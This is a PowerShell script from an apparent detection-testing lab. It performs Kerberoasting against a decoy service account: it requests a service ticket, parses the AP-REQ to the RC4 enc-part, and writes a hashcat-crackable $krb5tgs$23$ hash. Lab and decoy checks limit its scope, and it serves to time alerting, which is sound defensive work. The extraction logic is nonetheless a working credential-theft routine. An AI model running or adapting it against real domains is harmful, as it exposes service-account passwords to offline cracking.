<#
.SYNOPSIS
    RASD-Lab · request the crackable decoy's service ticket and write its roastable hash (item 2.1).
.DESCRIPTION
    Item 2.1 measures the time from the ticket request to the crack to the alert. The red test
    `crackable_decoy_use` deliberately does not export the ticket; this does, for a lab crack of your own.
    It requests one service ticket for the decoy svc_intranet_app the way any Kerberoasting tool does,
    reads the AP-REQ the request builds, walks its DER to the ticket's RC4 enc-part, and writes the
    hashcat -m 13100 string ($krb5tgs$23$) to the path given. It refuses an account that is not the decoy
    (by its description) and any encryption but RC4 (etype 23): a decoy issued AES is not the 2.1 case.
    Lab use only, under the lab guard.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory)] [switch] $LabConfirmed,
    [Parameter(Mandatory)] [string] $Out
)
Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
if (-not $LabConfirmed) { throw 'Refusing to run without -LabConfirmed.' }
. (Join-Path $PSScriptRoot '..\..\red\lab\RasdLabGuard.ps1')
Assert-RasdLab

$account = 'svc_intranet_app'
$decoyDescription = 'Intranet portal application pool identity (INTRANET01)'
$searcher = [adsisearcher]"(&(objectCategory=person)(sAMAccountName=$account))"
foreach ($p in 'samaccountname', 'serviceprincipalname', 'description') { $null = $searcher.PropertiesToLoad.Add($p) }
$found = $searcher.FindOne()
if (-not $found) { throw "the crackable decoy $account does not exist: deploy the decoys first" }
if ([string]($found.Properties['description'] | Select-Object -First 1) -ne $decoyDescription) {
    throw "$account does not carry the decoy's description; refusing a possibly real account"
}
$spn = [string]($found.Properties['serviceprincipalname'] | Select-Object -First 1)
$realm = ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).Name.ToUpper()

& klist.exe purge | Out-Null
Add-Type -AssemblyName System.IdentityModel
$token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
$apreq = $token.GetRequest()

function Read-Tlv([byte[]] $b, [int] $i) {
    $tag = $b[$i]; $j = $i + 1; $len = $b[$j]; $j++
    if ($len -band 0x80) {
        $n = $len -band 0x7f; $len = 0
        for ($k = 0; $k -lt $n; $k++) { $len = ($len -shl 8) -bor $b[$j]; $j++ }
    }
    [pscustomobject]@{ Tag = $tag; Content = $j; End = $j + $len }
}
function Get-Child([byte[]] $b, [int] $from, [int] $to, [int] $tag) {
    $i = $from
    while ($i -lt $to) {
        $t = Read-Tlv $b $i
        if ($t.Tag -eq $tag) { return $t }
        $i = $t.End
    }
    throw ("no child with tag 0x{0:x2} between {1} and {2}" -f $tag, $from, $to)
}

# GetRequest() returns the AP-REQ inside a GSS-API InitialContextToken ([APPLICATION 0] 0x60: the Kerberos
# mechanism OID, a two-byte token id, then the AP-REQ). Step over the wrapper to the AP-REQ (0x6E).
$apreqStart = 0
if ($apreq[0] -eq 0x60) {
    $wrap = Read-Tlv $apreq 0
    $oid = Read-Tlv $apreq $wrap.Content         # the mechanism OID (1.2.840.113554.1.2.2)
    $apreqStart = $oid.End + 2                    # skip the two-byte token id (01 00 = AP-REQ)
}
# AP-REQ [APPLICATION 14] -> SEQUENCE -> [3] ticket -> [APPLICATION 1] -> SEQUENCE -> [3] enc-part ->
# SEQUENCE(EncryptedData) -> [0] etype, [2] cipher -> OCTET STRING
$apreqTlv = Read-Tlv $apreq $apreqStart
if ($apreqTlv.Tag -ne 0x6e) { throw ("expected the AP-REQ (0x6e) but found tag 0x{0:x2}" -f $apreqTlv.Tag) }
$seq      = Read-Tlv $apreq $apreqTlv.Content
$ticket3  = Get-Child $apreq $seq.Content $seq.End 0xA3
$ticketApp = Read-Tlv $apreq $ticket3.Content
$tseq     = Read-Tlv $apreq $ticketApp.Content
$enc3     = Get-Child $apreq $tseq.Content $tseq.End 0xA3
$encseq   = Read-Tlv $apreq $enc3.Content
$etype0   = Get-Child $apreq $encseq.Content $encseq.End 0xA0
$etypeInt = Read-Tlv $apreq $etype0.Content
$etype    = 0; for ($k = $etypeInt.Content; $k -lt $etypeInt.End; $k++) { $etype = ($etype -shl 8) -bor $apreq[$k] }
if ($etype -ne 23) { throw "the ticket enc-part is etype $etype, not RC4 (23): nothing to roast for 2.1 on this account" }
$cipher2  = Get-Child $apreq $encseq.Content $encseq.End 0xA2
$octet    = Read-Tlv $apreq $cipher2.Content

$bytes = $apreq[$octet.Content .. ($octet.End - 1)]
$hex = -join ($bytes | ForEach-Object { $_.ToString('x2') })
$checksum = $hex.Substring(0, 32)
$edata = $hex.Substring(32)
$user = $account
$hash = "`$krb5tgs`$23`$*$user`$$realm`$$spn*`$$checksum`$$edata"
[System.IO.File]::WriteAllText($Out, $hash + "`n")
Write-Host "wrote the roastable hash of $account ($spn, etype 23, $($bytes.Length) cipher bytes) to $Out"
Write-Host "4769 was logged on the domain controller at the moment of the request"
